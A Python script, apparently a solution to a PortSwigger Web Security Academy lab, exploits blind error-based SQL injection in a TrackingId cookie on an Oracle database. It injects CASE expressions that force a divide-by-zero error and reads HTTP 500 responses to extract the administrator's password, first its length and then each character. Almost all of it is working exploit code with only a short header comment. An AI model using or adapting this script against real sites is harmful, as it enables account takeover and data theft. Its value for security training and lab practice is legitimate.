import requests

# Blind SQL injection with conditional errors (error-based)
# Platform: PortSwigger Web Security Academy
#
# How it works:
# The TrackingId cookie value goes into a SQL query on the server (Oracle
# database). By injecting a CASE expression that triggers a divide-by-zero
# error (TO_CHAR(1/0)) only when a condition is true, we can tell TRUE from
# FALSE by checking the HTTP status code (500 = error = condition was true).

TARGET_URL = "https://YOUR-LAB-ID.web-security-academy.net/filter?category=Pets"
TRACKING_ID = "YOUR-TRACKING-ID"
SESSION_COOKIE = "YOUR-SESSION-COOKIE"

characters = 'abcdefghijklmnopqrstuvwxyz1234567890'


def get_length():
    for i in range(1, 101):
        cookie = {'TrackingId': TRACKING_ID, 'session': SESSION_COOKIE}
        payload = (
            f"'||(SELECT CASE WHEN (LENGTH((select password from users where "
            f"username='administrator'))={i}) THEN TO_CHAR(1/0) ELSE NULL END "
            f"FROM dual)||'"
        )
        cookie['TrackingId'] = cookie['TrackingId'] + payload
        r = requests.get(TARGET_URL, cookies=cookie)
        if r.status_code == 500:
            return i


def get_data(length):
    temp = ""
    for i in range(1, length + 1):
        for char in characters:
            cookie = {'TrackingId': TRACKING_ID, 'session': SESSION_COOKIE}
            payload = (
                f"'||(SELECT CASE WHEN (SUBSTR((select password from users where "
                f"username='administrator'), {i}, 1) = '{char}') THEN TO_CHAR(1/0) "
                f"ELSE NULL END FROM dual)||'"
            )
            cookie['TrackingId'] = cookie['TrackingId'] + payload
            r = requests.get(TARGET_URL, cookies=cookie)
            if r.status_code == 500:
                temp += char
                break
    return temp


if __name__ == "__main__":
    length = get_length()
    print(f"Password length: {length}")
    print("Dumping data... please be patient.")
    data = get_data(length)
    print(f"Got it: {data}")
